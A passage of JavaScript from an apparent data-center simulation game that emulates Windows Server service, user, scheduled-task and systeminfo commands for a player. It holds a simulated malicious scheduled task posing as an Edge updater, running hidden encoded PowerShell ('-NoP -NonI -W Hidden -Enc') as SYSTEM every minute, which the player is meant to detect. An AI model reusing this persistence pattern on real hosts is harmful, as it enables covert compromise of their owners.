    return obj('System.ServiceProcess.ServiceController', { Status: s.run ? 'Running' : 'Stopped', Name: s.name, DisplayName: s.disp, StartType: s.start, ServiceName: s.name, CanPauseAndContinue: false, CanShutdown: s.run, CanStop: s.run && s.flag !== 'nostop', ServiceType: /^(vmms|sshd|WinDefend|msdtc|MsMpEng)$/.test(s.name) ? 'Win32OwnProcess' : 'Win32ShareProcess', MachineName: '.', DependentServices: [], RequiredServices: [] }, { __s: s, __str: 'System.ServiceProcess.ServiceController' });
  }
  VIEWS['System.ServiceProcess.ServiceController'] = { table: [col('Status', 'Status', 'l', 8), col('Name', 'Name', 'l', 18), col('DisplayName', 'DisplayName')], cls: (o) => (o.Status === 'Stopped' && o.StartType === 'Automatic' ? 'warn' : null) };
  function findSvcs(c, key) {
    const all = services(c.env);
    const out = [];
    if (c.P[key] == null && c.P.DisplayName == null) { for (const o of c.input) if (isObj(o) && o.__s) out.push(all.find((s) => s.name === o.__s.name)); return out.filter(Boolean); }
    for (const q of toList(c.P[key] != null ? c.P[key] : c.P.DisplayName)) {
      const re = wildRe(fmtValue(q));
      const hit = all.filter((s) => (c.P[key] != null ? re.test(s.name) || (!hasWild(fmtValue(q)) && lower(s.disp) === lower(q)) : re.test(s.disp)));
      if (!hit.length && !hasWild(fmtValue(q))) c.err({ msg: "Cannot find any service with service name '" + fmtValue(q) + "'.", kind: 'ObjectNotFound', target: fmtValue(q), exc: 'ServiceCommandException', id: 'NoServiceFoundForGivenName' });
      out.push(...hit);
    }
    return out;
  }
  def('Get-Service', 'Name|ServiceName:0 DisplayName DependentServices! RequiredServices|SDO|ServicesDependedOn! Include Exclude InputObject ComputerName', (c) => {
    for (const s of (c.P.Name == null && c.P.DisplayName == null && !c.input.length ? services(c.env) : findSvcs(c, 'Name'))) c.out(svcObj(s));
  }, { alias: 'gsv', syn: 'Serviços: Get-Service vmms,sshd' });
  function svcAction(c, act) {
    const ws = winState(c.env);
    for (const s of findSvcs(c, 'Name')) {
      const label = s.disp + ' (' + s.name + ')';
      if (c.whatIf(act === 'stop' ? 'Stop-Service' : act === 'start' ? 'Start-Service' : 'Restart-Service', label)) continue;
      if ((act === 'stop' || act === 'restart') && s.flag === 'nostop') { c.err({ msg: "Service '" + label + "' cannot be stopped due to the following error: Cannot stop " + s.name + " service on computer '.'.", cat: 'CloseError: (System.ServiceProcess.ServiceController:ServiceController) [' + c.spec.name + '], ServiceCommandException', id: 'CouldNotStopService,Microsoft.PowerShell.Commands.' + c.spec.name.replace('-', '') + 'Command' }); continue; }
      if (act === 'stop' && s.flag === 'hv') { c.note('(recusado pelo NOC: sem o ' + s.name + ' o host perde a gerência das VMs dos clientes — use Restart-Service ' + s.name + ')'); continue; }
      if (act === 'stop' && s.flag === 'session') { c.note('(recusado pelo NOC: parar o sshd derrubaria a sua própria sessão)'); continue; }
      if ((act === 'start' || act === 'restart') && s.start === 'Disabled') { c.err({ msg: "Service '" + label + "' cannot be started due to the following error: Cannot start service " + s.name + " on computer '.'.", cat: 'OpenError: (System.ServiceProcess.ServiceController:ServiceController) [' + c.spec.name + '], ServiceCommandException', id: 'CouldNotStartService,Microsoft.PowerShell.Commands.' + c.spec.name.replace('-', '') + 'Command' }); continue; }
      if (act === 'restart' && !s.run) c.warn("Waiting for service '" + label + "' to start...");
      ws.svc[s.name] = act !== 'stop';
      if (act === 'restart' && s.name === 'vmms') c.note('(vmms reiniciado: as VMs continuam rodando, só a gerência piscou)');
      if (c.P.PassThru) c.out(svcObj(Object.assign({}, s, { run: act !== 'stop' })));
    }
  }
  def('Stop-Service', 'Name|ServiceName:0 DisplayName InputObject Force! NoWait! PassThru! Include Exclude', (c) => svcAction(c, 'stop'), { alias: 'spsv', syn: 'Para um serviço' });
  def('Start-Service', 'Name|ServiceName:0 DisplayName InputObject PassThru! Include Exclude', (c) => svcAction(c, 'start'), { alias: 'sasv', syn: 'Inicia um serviço' });
  def('Restart-Service', 'Name|ServiceName:0 DisplayName InputObject Force! PassThru! Include Exclude', (c) => svcAction(c, 'restart'), { syn: 'Reinicia um serviço' });
  def('Set-Service', 'Name|ServiceName:0 DisplayName StartupType|StartMode|SM|ST Status Description InputObject PassThru!', (c) => {
    const ws = winState(c.env);
    for (const s of findSvcs(c, 'Name')) {
      if (c.P.StartupType != null) ws.mode[s.name] = { automatic: 'Automatic', manual: 'Manual', disabled: 'Disabled', automaticdelayedstart: 'Automatic' }[lower(c.P.StartupType)] || s.start;
      if (c.P.Status != null) ws.svc[s.name] = lower(c.P.Status) === 'running';
    }
  }, { syn: 'Muda o tipo de inicialização' });
  native('sc', (c) => {
    const [op0, name] = c.argv;
    const op = lower(op0);
    const s = name && services(c.env).find((x) => lower(x.name) === lower(name));
    if (!op) { c.outAll(['DESCRIPTION:', '        SC is a command line program used for communicating with the', '        Service Control Manager and services.', 'USAGE:', '        sc <server> [command] [service name] <option1> <option2>...']); return; }
    if ((op === 'query' || op === 'queryex' || op === 'qc' || op === 'stop' || op === 'start') && name && !s) { c.out('[SC] EnumQueryServicesStatus:OpenService FAILED 1060:'); c.out(''); c.out('The specified service does not exist as an installed service.'); c.out(''); c.exit = 1060; return; }
    const block = (x) => ['', 'SERVICE_NAME: ' + x.name, '        TYPE               : ' + (x.name === 'vmms' || x.name === 'sshd' ? '10  WIN32_OWN_PROCESS' : '30  WIN32'), '        STATE              : ' + (x.run ? '4  RUNNING' : '1  STOPPED'), '                                (' + (x.run ? 'STOPPABLE, NOT_PAUSABLE, ACCEPTS_SHUTDOWN' : 'NOT_STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN') + ')', '        WIN32_EXIT_CODE    : 0  (0x0)', '        SERVICE_EXIT_CODE  : 0  (0x0)', '        CHECKPOINT         : 0x0', '        WAIT_HINT          : 0x0'];
    if (op === 'query' || op === 'queryex') { for (const x of s ? [s] : services(c.env).filter((y) => y.run)) c.outAll(block(x)); return; }
    if (op === 'qc') { c.outAll(['[SC] QueryServiceConfig SUCCESS', '', 'SERVICE_NAME: ' + s.name, '        TYPE               : 10  WIN32_OWN_PROCESS', '        START_TYPE         : ' + ({ Automatic: '2   AUTO_START', Manual: '3   DEMAND_START', Disabled: '4   DISABLED' }[s.start]), '        ERROR_CONTROL      : 1   NORMAL', '        BINARY_PATH_NAME   : C:\\Windows\\system32\\svchost.exe -k netsvcs -p', '        DISPLAY_NAME       : ' + s.disp, '        SERVICE_START_NAME : LocalSystem']); return; }
    if (op === 'stop' || op === 'start') {
      const fake = { env: c.env, P: { Name: name }, input: [], spec: { name: op === 'stop' ? 'Stop-Service' : 'Start-Service' }, whatIf: () => false, err: (r) => { c.out('[SC] ' + (op === 'stop' ? 'ControlService' : 'StartService') + ' FAILED 1052:'); c.out(''); c.out('The requested control is not valid for this service.'); c.exit = 1052; void r; }, note: c.note, warn: () => {}, out: () => {} };
      svcAction(fake, op);
      if (!c.exit) c.outAll(block(Object.assign({}, s, { run: op === 'start' })));
      return;
    }
    c.out('[SC] ' + op0 + ': operação não simulada (use query, queryex, qc, start, stop)');
  });
  native('net', (c) => {
    const [a0, a1] = c.argv.map(lower);
    if (a0 === 'user' && !a1) { c.outAll(['', 'User accounts for \\\\' + host(c.dev), '', '-------------------------------------------------------------------------------', 'Administrator            DefaultAccount           Guest', 'WDAGUtilityAccount', 'The command completed successfully.', '']); return; }
    if (a0 === 'user' && a1) { if (a1 !== 'administrator') { c.outAll(['The user name could not be found.', '', 'More help is available by typing NET HELPMSG 2221.', '']); c.exit = 2; return; } c.outAll(['User name                    Administrator', 'Full Name', 'Comment                      Built-in account for administering the computer/domain', 'Account active               Yes', 'Account expires              Never', '', 'Local Group Memberships      *Administrators', 'Global Group memberships     *None', 'The command completed successfully.', '']); return; }
    if (a0 === 'localgroup') { c.outAll(['Alias name     administrators', 'Comment        Administrators have complete and unrestricted access to the computer/domain', '', 'Members', '', '-------------------------------------------------------------------------------', 'Administrator', 'DC\\Domain Admins', 'The command completed successfully.', '']); return; }
    if (a0 === 'start' && !a1) { c.out('These Windows services are started:'); c.out(''); for (const s of services(c.env).filter((x) => x.run)) c.out('   ' + s.disp); c.out(''); c.out('The command completed successfully.'); return; }
    if ((a0 === 'start' || a0 === 'stop') && a1) {
      const s = services(c.env).find((x) => lower(x.name) === a1 || lower(x.disp) === a1);
      if (!s) { c.outAll(['The service name is invalid.', '', 'More help is available by typing NET HELPMSG 2185.', '']); c.exit = 2; return; }
      const fake = { env: c.env, P: { Name: s.name }, input: [], spec: { name: a0 === 'stop' ? 'Stop-Service' : 'Start-Service' }, whatIf: () => false, err: () => { c.outAll(['The requested pause, continue, or stop is not valid for this service.', '', 'More help is available by typing NET HELPMSG 2191.']); c.exit = 2; }, note: c.note, warn: () => {}, out: () => {} };
      svcAction(fake, a0);
      if (!c.exit) c.outAll(['The ' + s.disp + ' service is ' + (a0 === 'stop' ? 'stopping.' : 'starting.'), 'The ' + s.disp + ' service was ' + (a0 === 'stop' ? 'stopped' : 'started') + ' successfully.', '']);
      return;
    }
    c.outAll(['The syntax of this command is:', '', 'NET', '    [ ACCOUNTS | COMPUTER | CONFIG | CONTINUE | FILE | GROUP | HELP |', '      HELPMSG | LOCALGROUP | PAUSE | SESSION | SHARE | START |', '      STATISTICS | STOP | TIME | USE | USER | VIEW ]', '']);
  });
  def('Get-LocalUser', 'Name:0 SID', (c) => {
    const list = [['Administrator', true, 'Built-in account for administering the computer/domain'], ['DefaultAccount', false, 'A user account managed by the system.'], ['Guest', false, 'Built-in account for guest access to the computer/domain'], ['WDAGUtilityAccount', false, 'A user account managed and used by the system for Windows Defender Application Guard scenarios.']];
    const re = c.P.Name != null ? wildRe(fmtValue(c.P.Name)) : null;
    for (const [n, e, d] of list) if (!re || re.test(n)) c.out(obj('Microsoft.PowerShell.Commands.LocalUser', { Name: n, Enabled: e, Description: d }));
  }, { mod: 'Microsoft.PowerShell.Commands', syn: 'Usuários locais' });
  VIEWS['Microsoft.PowerShell.Commands.LocalUser'] = { table: [col('Name', 'Name', 'l', 18), col('Enabled', 'Enabled', 'l', 7), col('Description', 'Description')] };
  def('Get-LocalGroupMember', 'Group|Name:0 Member', (c) => {
    c.out(obj('Microsoft.PowerShell.Commands.LocalPrincipal', { ObjectClass: 'User', Name: host(c.dev) + '\\Administrator', PrincipalSource: 'Local' }));
    c.out(obj('Microsoft.PowerShell.Commands.LocalPrincipal', { ObjectClass: 'Group', Name: 'DC\\Domain Admins', PrincipalSource: 'ActiveDirectory' }));
  }, { syn: 'Membros de um grupo local' });

  // =====================================================================
  // Tarefas agendadas
  // =====================================================================
  const TASKS = [
    ['\\Microsoft\\Windows\\.NET Framework\\', '.NET Framework NGEN v4.0.30319', 'Ready'], ['\\Microsoft\\Windows\\.NET Framework\\', '.NET Framework NGEN v4.0.30319 64', 'Ready'], ['\\Microsoft\\Windows\\Chkdsk\\', 'ProactiveScan', 'Ready'], ['\\Microsoft\\Windows\\Defrag\\', 'ScheduledDefrag', 'Ready'],
    ['\\Microsoft\\Windows\\DiskCleanup\\', 'SilentCleanup', 'Ready'], ['\\Microsoft\\Windows\\Server Manager\\', 'ServerManager', 'Ready'], ['\\Microsoft\\Windows\\Servicing\\', 'StartComponentCleanup', 'Ready'], ['\\Microsoft\\Windows\\Time Synchronization\\', 'SynchronizeTime', 'Ready'],
    ['\\Microsoft\\Windows\\TPM\\', 'Tpm-Maintenance', 'Ready'], ['\\Microsoft\\Windows\\UpdateOrchestrator\\', 'Schedule Scan', 'Ready'], ['\\Microsoft\\Windows\\Windows Defender\\', 'Windows Defender Cache Maintenance', 'Ready'], ['\\Microsoft\\Windows\\Windows Defender\\', 'Windows Defender Cleanup', 'Ready'],
    ['\\Microsoft\\Windows\\Windows Defender\\', 'Windows Defender Scheduled Scan', 'Ready'], ['\\Microsoft\\Windows\\Windows Defender\\', 'Windows Defender Verification', 'Ready'], ['\\Microsoft\\Windows\\WindowsUpdate\\', 'Scheduled Start', 'Ready'],
  ];
  function tasks(env) {
    const out = [];
    const t = taskAlive(env.state, env.dev);
    if (t) out.push({ path: '\\', name: TASK, state: 'Running', evil: true, at: t.openedAt });
    for (const [path, name, state] of TASKS) out.push({ path, name, state });
    return out;
  }
  function taskObj(env, t) {
    const act = t.evil ? obj('Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_TaskExecAction', { Id: null, Arguments: '-NoP -NonI -W Hidden -Enc ' + ENC, Execute: 'powershell.exe', WorkingDirectory: null, PSComputerName: null }, { __str: 'MSFT_TaskExecAction' })
      : obj('Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_TaskComHandlerAction', { Id: null, ClassId: '{' + T.linux.uuid('cls' + t.name).toUpperCase() + '}', Data: null, PSComputerName: null }, { __str: 'MSFT_TaskComHandlerAction' });
    const trig = obj('MSFT_TaskTrigger', { Enabled: true, Repetition: t.evil ? 'PT1M' : null }, { __str: t.evil ? 'MSFT_TaskTimeTrigger' : 'MSFT_TaskDailyTrigger' });
    return obj('Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_ScheduledTask', { Actions: [act], Author: t.evil ? 'Microsoft Corporation' : 'Microsoft Corporation', Date: t.evil ? P.fmtDate(P.kOf(t.at), 's') : null, Description: t.evil ? 'Keeps your Microsoft software up to date.' : null, Documentation: null, Principal: t.evil ? 'MSFT_TaskPrincipal2 (SYSTEM, HighestAvailable)' : 'MSFT_TaskPrincipal2', SecurityDescriptor: null, Settings: 'MSFT_TaskSettings3', Source: null, State: t.state, TaskName: t.name, TaskPath: t.path, Triggers: [trig], URI: t.path + t.name, Version: null, PSComputerName: null }, { __t2: t, __str: 'MSFT_ScheduledTask (TaskName = "' + t.name + '", TaskPath = "' + t.path + '")' });
  }
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_ScheduledTask'] = {
    table: [col('TaskPath', 'TaskPath', 'l', 46), col('TaskName', 'TaskName', 'l', 33), col('State', 'State')],
    cls: (o) => (o.__t2 && o.__t2.evil ? 'err' : null),
  };
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_TaskExecAction'] = { list: ['Id', 'Arguments', 'Execute', 'WorkingDirectory', 'PSComputerName'].map((k) => col(k)) };
  function findTasks(c) {
    const all = tasks(c.env);
    if (c.P.TaskName == null && c.P.TaskPath == null) { const fromPipe = c.input.filter((o) => isObj(o) && o.__t2).map((o) => o.__t2); return fromPipe.length ? fromPipe : all; }
    const out = [];
    for (const q of toList(c.P.TaskName != null ? c.P.TaskName : '*')) {
      const re = wildRe(fmtValue(q));
      const rp = c.P.TaskPath != null ? wildRe(fmtValue(c.P.TaskPath)) : null;
      const hit = all.filter((t) => re.test(t.name) && (!rp || rp.test(t.path)));
      if (!hit.length) c.err({ msg: "No MSFT_ScheduledTask objects found with property 'TaskName' equal to '" + fmtValue(q) + "'.  Verify the value of the property and retry.", cat: 'ObjectNotFound: (' + fmtValue(q) + ':String) [' + c.spec.name + '], CimJobException', id: 'CmdletizationQuery_NotFound_TaskName,' + c.spec.name });
      out.push(...hit);
    }
    return out;
  }
  def('Get-ScheduledTask', 'TaskName:0 TaskPath:1 CimSession', (c) => {
    const list = findTasks(c);
    for (const t of list) c.out(taskObj(c.env, t));
    if (list.some((t) => t.evil) && c.P.TaskName == null) c.note('(TaskPath "\\" e nome imitando o EdgeUpdate: veja o que ela executa com (Get-ScheduledTask -TaskName MicrosoftEdge*).Actions)');
  }, { mod: 'ScheduledTasks', fq: '', syn: 'Tarefas agendadas' });
  def('Get-ScheduledTaskInfo', 'TaskName:0 TaskPath:1 InputObject', (c) => {
    for (const t of findTasks(c)) c.out(obj('Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_TaskDynamicInfo', { LastRunTime: P.mkDate(t.evil ? c.state.time.hour : c.state.time.hour - 20, t.evil ? Math.max(0, (c.env.session.secs || 60) - 60) : 300), LastTaskResult: t.evil ? 267009 : 0, NextRunTime: t.evil ? P.mkDate(c.state.time.hour, Math.min(3599, (c.env.session.secs || 0) + 60)) : P.mkDate(c.state.time.hour + 4, 0), NumberOfMissedRuns: 0, TaskName: t.name, TaskPath: t.path, PSComputerName: null }));
  }, { syn: 'Última/próxima execução de uma tarefa' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_TaskDynamicInfo'] = { list: ['LastRunTime', 'LastTaskResult', 'NextRunTime', 'NumberOfMissedRuns', 'TaskName', 'TaskPath', 'PSComputerName'].map((k) => col(k)) };
  function dropTask(c, t, how) {
    if (t.evil) { SEC().removeCron(c.env.state, c.env.dev.id); return; }
    c.note('(a tarefa ' + t.path + t.name + ' é do próprio Windows — o NOC não remove tarefas do sistema)');
    void how;
  }
  def('Unregister-ScheduledTask', 'TaskName:0 TaskPath:1 InputObject CimSession PassThru!', (c) => {
    const list = findTasks(c).filter((t) => c.P.TaskName != null || c.input.length);
    if (!list.length) return;
    c.confirm(list, (t) => ({ title: 'Confirm', lines: ['Are you sure you want to perform this action?', "Performing operation 'Delete' on Target '" + t.path + t.name + "'."] }), (t) => { dropTask(c, t, 'unregister'); return []; }, { always: true });
  }, { mod: 'ScheduledTasks', syn: 'Apaga uma tarefa: Unregister-ScheduledTask -TaskName X -Confirm:$false' });
  def('Disable-ScheduledTask', 'TaskName:0 TaskPath:1 InputObject CimSession', (c) => {
    for (const t of findTasks(c)) { dropTask(c, t, 'disable'); c.out(taskObj(c.env, Object.assign({}, t, { state: 'Disabled' }))); }
  }, { mod: 'ScheduledTasks', syn: 'Desativa uma tarefa' });
  def('Stop-ScheduledTask', 'TaskName:0 TaskPath:1 InputObject CimSession', () => {}, { syn: 'Interrompe a execução atual da tarefa' });
  def('Start-ScheduledTask', 'TaskName:0 TaskPath:1 InputObject CimSession', () => {}, { syn: 'Roda uma tarefa agora' });
  native('schtasks', (c) => {
    const a = c.argv.map(lower);
    const arg = (k) => { const i = a.indexOf(k); return i >= 0 ? c.argv[i + 1] : null; };
    const list = tasks(c.env);
    if (a.includes('/delete')) {
      const tn = (arg('/tn') || '').replace(/^\\/, '');
      const t = list.find((x) => lower(x.name) === lower(tn) || lower(x.path + x.name) === lower('\\' + tn));
      if (!t) { c.out('ERROR: The system cannot find the file specified.'); c.exit = 1; return; }
      const done = () => { const fake = { env: c.env, note: c.note }; dropTask(fake, t); return ['SUCCESS: The scheduled task "' + t.name + '" was successfully deleted.']; };
      if (a.includes('/f')) { c.outAll(done()); return; }
      c.R.display.push('WARNING: Are you sure you want to remove the task "' + t.path + t.name + '" (Y/N)? ');
      c.R.halt = true;
      c.env.ctx.pending = (e2, ans) => { if (/^y/i.test(ans.trim())) e2.lines(done()); else e2.out('INFO: The scheduled task "' + t.name + '" was not deleted.'); };
      return;
    }
    if (a.includes('/change') && a.includes('/disable')) { const tn = (arg('/tn') || '').replace(/^\\/, ''); const t = list.find((x) => lower(x.name) === lower(tn)); if (!t) { c.out('ERROR: The system cannot find the file specified.'); c.exit = 1; return; } dropTask({ env: c.env, note: c.note }, t); c.out('SUCCESS: The parameters of scheduled task "' + t.name + '" have been changed.'); return; }
    if (a.includes('/query') || !a.length) {
      if (a.includes('/v') && a.includes('/tn')) { const tn = lower(arg('/tn') || '').replace(/^\\/, ''); const t = list.find((x) => lower(x.name) === tn); if (!t) { c.out('ERROR: The system cannot find the file specified.'); c.exit = 1; return; } c.outAll(['', 'Folder: ' + t.path.replace(/\\$/, '') || '\\', 'HostName:                             ' + host(c.dev), 'TaskName:                             ' + t.path + t.name, 'Status:                               ' + t.state, 'Author:                               Microsoft Corporation', 'Task To Run:                          ' + (t.evil ? 'powershell.exe -NoP -NonI -W Hidden -Enc ' + ENC : 'COM handler'), 'Run As User:                          SYSTEM', 'Schedule Type:                        ' + (t.evil ? 'One Time Only, Minute ' : 'Daily '), 'Repeat: Every:                        ' + (t.evil ? '0 Hour(s), 1 Minute(s)' : 'Disabled')]); return; }
      const byFolder = {};
      for (const t of list) (byFolder[t.path] = byFolder[t.path] || []).push(t);
      for (const f of Object.keys(byFolder).sort()) {
        c.outAll(['', 'Folder: ' + (f === '\\' ? '\\' : f.replace(/\\$/, '')), 'TaskName                                 Next Run Time          Status', '======================================== ====================== ===============']);
        for (const t of byFolder[f]) c.out(pad(t.name.slice(0, 40), 40) + ' ' + pad(t.evil ? P.dShort(c.env.now()) + ' ' + P.tLong(P.kOf(c.state.time.hour, Math.min(3599, (c.env.session.secs || 0) + 60))) : 'N/A', 22) + ' ' + t.state);
      }
      return;
    }
    c.out('ERROR: Invalid syntax. Type "SCHTASKS /?" for usage.');
    c.exit = 1;
  });

  // =====================================================================
  // Sistema
  // =====================================================================
  function osName(dev) { return 'Microsoft ' + DCT.sim.hw.osOf(dev.config).name; }
  function edition(dev) { return /Datacenter/.test(DCT.sim.hw.osOf(dev.config).name) ? 'ServerDatacenter' : 'ServerStandard'; }
  function memInfo(env) {
    const sp = DCT.sim.hw.specs(env.dev);
    const totalMB = sp.ramGB * 1024;
    const vmMB = vms().ofHost(env.state, env.dev.id).filter((c) => vms().state(env.state, c) !== 'shut off' && vms().state(env.state, c) !== 'crashed').reduce((a, c) => a + c.req.ramGB * 1024, 0);
    const mn = minerAlive(env.state, env.dev);
    const used = Math.min(totalMB - 512, 5800 + (DCT.sim.hw.hasGui(env.dev) ? 1400 : 0) + vmMB + (mn ? 2350 : 0) + hash('m' + env.state.time.hour) % 600);
    return { totalMB, freeMB: totalMB - used, usedMB: used };
  }
  native('hostname', (c) => c.out(host(c.dev)));
  native('mstsc', (c) => {
    const q = (c.argv.find((a) => /^[/-]v:/i.test(a)) || '').replace(/^[/-]v:/i, '');
    if (!q) return c.note('(mstsc abre a Área de Trabalho Remota: mstsc /v:srv-02)');
    const r = T.resolve(c.state, q);
    if (!r || !r.dev || T.cat(r.dev) !== 'server' || !DCT.sim.hw.isWindows(r.dev)) return c.note('(Remote Desktop can\'t connect to the remote computer ' + q + ': o destino não é um Windows Server)');
    DCT.bus.emit('rdp', r.dev.id);
  });
  native('whoami', (c) => {
    const a = c.argv.map(lower);
    if (a.includes('/user')) { c.outAll(['', 'USER INFORMATION', '----------------', '', 'User Name        SID', '================ ============================================', 'dc\\administrator S-1-5-21-' + (hash('dom') % 900000000 + 1000000000) + '-' + (hash('dom2') % 900000000 + 1000000000) + '-500']); return; }
    if (a.includes('/priv')) { c.outAll(['', 'PRIVILEGES INFORMATION', '----------------------', '', 'Privilege Name                            Description                                                        State', '========================================= ================================================================== =======', 'SeShutdownPrivilege                       Shut down the system                                               Enabled', 'SeDebugPrivilege                          Debug programs                                                     Enabled', 'SeBackupPrivilege                         Back up files and directories                                      Enabled', 'SeRestorePrivilege                        Restore files and directories                                      Enabled', 'SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled', 'SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled']); return; }
    if (a.includes('/groups')) { c.outAll(['', 'GROUP INFORMATION', '-----------------', '', 'Group Name                                  Type             SID          Attributes', '=========================================== ================ ============ ===============================================================', 'Everyone                                    Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group', 'BUILTIN\\Administrators                      Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner', 'BUILTIN\\Users                               Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group', 'NT AUTHORITY\\NETWORK                        Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group', 'Mandatory Label\\High Mandatory Level        Label            S-1-16-12288']); return; }
    c.out('dc\\administrator');
  });
  function sysinfoLines(env) {
    const { state, dev } = env;
    const sp = DCT.sim.hw.specs(dev);
    const cpu = HW.cpus[dev.config.cpu];
    const amd = /AMD/.test(cpu.name);
    const m = memInfo(env);
    const boot = P.mkDate(dev.bootAt || 0, 644);
    const inst = P.mkDate(instHour(env), 1867);
    const dt = (d) => P.dShort(d.__k) + ', ' + P.tLong(d.__k);
    const L0 = (k, v) => pad(k + ':', 27) + v;
    const hot = hotfixes(env);
    const nics = DCT.sim.dcim.interfaces(dev).filter((i) => !i.mgmt);
    const out = ['', L0('Host Name', host(dev)), L0('OS Name', osName(dev)), L0('OS Version', BUILD + ' N/A Build 26100'), L0('OS Manufacturer', 'Microsoft Corporation'), L0('OS Configuration', 'Member Server'), L0('OS Build Type', 'Multiprocessor Free'), L0('Registered Owner', 'Windows User'), L0('Registered Organization', DCT.sim.company.name(state)), L0('Product ID', '00454-60000-00001-AA' + String(hash('pid' + dev.id) % 1000).padStart(3, '0')), L0('Original Install Date', dt(inst)), L0('System Boot Time', dt(boot)), L0('System Manufacturer', EQ[dev.model].vendor === 'Dell' ? 'Dell Inc.' : EQ[dev.model].vendor), L0('System Model', EQ[dev.model].name), L0('System Type', 'x64-based PC'), L0('Processor(s)', dev.config.cpuCount + ' Processor(s) Installed.')];
    for (let i = 0; i < dev.config.cpuCount; i++) out.push(' '.repeat(27) + '[' + T.z2(i + 1) + ']: ' + (amd ? 'AMD64 Family 25 Model 17 Stepping 1 AuthenticAMD' : 'Intel64 Family 6 Model 143 Stepping 8 GenuineIntel') + ' ~' + Math.round(cpu.ghz * 1000) + ' Mhz');
    out.push(L0('BIOS Version', (EQ[dev.model].vendor === 'Dell' ? 'Dell Inc. 2.3.5' : EQ[dev.model].vendor + ' U' + (50 + hash(dev.model) % 10)) + ', 8/27/2026'), L0('Windows Directory', 'C:\\Windows'), L0('System Directory', 'C:\\Windows\\system32'), L0('Boot Device', '\\Device\\HarddiskVolume1'), L0('System Locale', 'en-us;English (United States)'), L0('Input Locale', 'pt-br;Portuguese (Brazil)'), L0('Time Zone', '(UTC-03:00) Brasilia'), L0('Total Physical Memory', m.totalMB.toLocaleString('en-US') + ' MB'), L0('Available Physical Memory', m.freeMB.toLocaleString('en-US') + ' MB'), L0('Virtual Memory: Max Size', (m.totalMB + 32768).toLocaleString('en-US') + ' MB'), L0('Virtual Memory: Available', (m.freeMB + 30000).toLocaleString('en-US') + ' MB'), L0('Virtual Memory: In Use', (m.usedMB + 2768).toLocaleString('en-US') + ' MB'), L0('Page File Location(s)', 'C:\\pagefile.sys'), L0('Domain', 'dc.local'), L0('Logon Server', '\\\\DC01'), L0('Hotfix(s)', hot.length + ' Hotfix(s) Installed.'));
    hot.forEach((h, i) => out.push(' '.repeat(27) + '[' + T.z2(i + 1) + ']: ' + h.id));
    out.push(L0('Network Card(s)', (nics.length + 1) + ' NIC(s) Installed.'));
    nics.forEach((ifc, i) => { const ps = T.portStatus(state, dev, ifc.name); out.push(' '.repeat(27) + '[' + T.z2(i + 1) + ']: ' + T.win.nicDesc(dev, ifc, i), ' '.repeat(33) + 'Connection Name: NIC' + (i + 1), ' '.repeat(33) + 'Status:          ' + (ps.st === 'connected' ? 'Hardware not present' : 'Media disconnected')); });
    out.push(' '.repeat(27) + '[' + T.z2(nics.length + 1) + ']: Hyper-V Virtual Ethernet Adapter', ' '.repeat(33) + 'Connection Name: vEthernet (External)', ' '.repeat(33) + 'DHCP Enabled:    No', ' '.repeat(33) + 'IP address(es)', ' '.repeat(33) + '[01]: ' + (T.primaryIp(state, dev) || '169.254.12.7'));
    out.push(L0('Hyper-V Requirements', 'A hypervisor has been detected. Features required for Hyper-V will not be displayed.'));
    return out;
  }
  native('systeminfo', (c) => { c.outAll(sysinfoLines(c.env)); });
  function hotfixes(env) {
    const base = 3 + (hash(env.dev.id) % 3);
    const out = [];
    for (let i = 0; i < base; i++) out.push({ id: 'KB50' + (36000 + hash(env.dev.id + i) % 9000), desc: i ? 'Update' : 'Security Update', at: instHour(env) + i });
    const S = SEC(), SD = DCT.data.security;
    for (const a of S.ensure(env.state).advisories) {
      if (!a.hosts.includes(env.dev.id) || S.hostStatus(env.state, a, env.dev.id) === 'vulnerable') continue;
      const k = T.win.kbOf(SD.advisories[a.kind].pkg);
      if (!out.some((x) => x.id === k.kb)) out.push({ id: k.kb, desc: 'Security Update', at: env.state.time.hour });
    }
    return out;
  }
  def('Get-HotFix', 'Id|HFID:0 Description ComputerName', (c) => {
    for (const h of hotfixes(c.env)) {
      if (c.P.Id != null && !toList(c.P.Id).some((x) => wildRe(fmtValue(x)).test(h.id))) continue;
      c.out(obj('System.Management.ManagementObject#root\\cimv2\\Win32_QuickFixEngineering', { Source: host(c.dev), Description: h.desc, HotFixID: h.id, InstalledBy: 'NT AUTHORITY\\SYSTEM', InstalledOn: P.mkDate(h.at - (h.at % 24), 0) }));
    }
  }, { syn: 'Atualizações instaladas' });
  VIEWS['System.Management.ManagementObject#root\\cimv2\\Win32_QuickFixEngineering'] = { table: [col('Source', 'Source', 'l', 13), col('Description', 'Description', 'l', 16), col('HotFixID', 'HotFixID', 'l', 13), col('InstalledBy', 'InstalledBy', 'l', 20), col('InstalledOn', 'InstalledOn', 'l', 22, (v) => (v ? P.dShort(v.__k) + ' 12:00:00 AM' : ''))] };
  def('Get-ComputerInfo', 'Property:0', (c) => {
    const { state, dev } = c.env;
    const sp = DCT.sim.hw.specs(dev);
    const cpu = HW.cpus[dev.config.cpu];
    const m = memInfo(c.env);
    const boot = P.mkDate(dev.bootAt || 0, 644);
    const o = {
